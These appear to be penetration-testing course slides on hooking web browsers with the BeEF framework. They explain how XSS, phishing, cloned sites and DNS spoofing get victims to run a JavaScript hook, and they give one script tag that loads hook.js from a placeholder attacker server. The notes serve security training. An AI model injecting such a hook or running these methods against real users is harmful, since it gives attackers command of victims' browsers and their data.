### Browser Hooking - value to pen-tester
* Penetration tester can assess the security posture of a target environment by using client-side attack vectors.
* Bypasses the hardened network perimeter and client system
* Examines exploitability within the context of the one open door: the web browser. 
* Web browsers can be footholds for launching attacks against the system from within the browser context.
### Browser Hooking- Overview
* The Browser Exploitation Framework is designed for testing and attacking web browsers. 
* Using BeEF, we can
* fingerprint web browsers,
* profile users, 
* attack the browser to further our access on target systems
* The BeEF framework leverages a number of different techniques to do this, but it all starts with “hooking” a browser.
* Creating a connection between the browser and our BeEF server. 
* This connection takes the form of a JavaScript hook that creates a heartbeat between the browser and the server. 
* This heartbeat allows us to send the browser JavaScript-based commands to execute
and then allows the browser to report the information back to us.
### Browser Hooking - General Methods
* Typically have to convince the browser to execute our JavaScript hook.
* This can be done through:
  * phishing using a reflected XSS vulnerability
  * phishing using a cloned site
  * DNS spoofing
packet injection.
* The Beef server hosts a script called hook.js
* Having a browser execute that script will cause it to be “hooked”
* <script src=http://BeEF-Server-IPorHostname:3000/hook.js”></script>

### BeEF "Commands" tab
* The Commands tab is where the majority of the tasks are executed within BeEF. 
* The Module Tree frame allows navigation of the BeEF modules. 
* Inside the folders, the modules have colored indicators that specify the visibility and usability of the module.
* Green lights
Indicate that the module should work on the hooked browser
and there should not be a visible impact to the person using the browser. 
* Orange
Indicates that the browser’s user may see a visible impact from running a module. 
* Grey 
Means that it is unknown whether the module will work
* Red:
Means that the module will likely not work. 
### BeEF Hooking Methods
* XSS: Take advantage of XSS vulnerabilities to trick browsers into connecting to and running the hook.js script on a BeEF server
* Phishing: Tricking users into visiting a page and collect inf
* Site-Cloning: Clone an existing site onto BeEF Server and trick users into visiting the cloned version. Executes hook script
* DNS Poisoning: Used in conjunction with Cloning, can force users to visit your cloned site
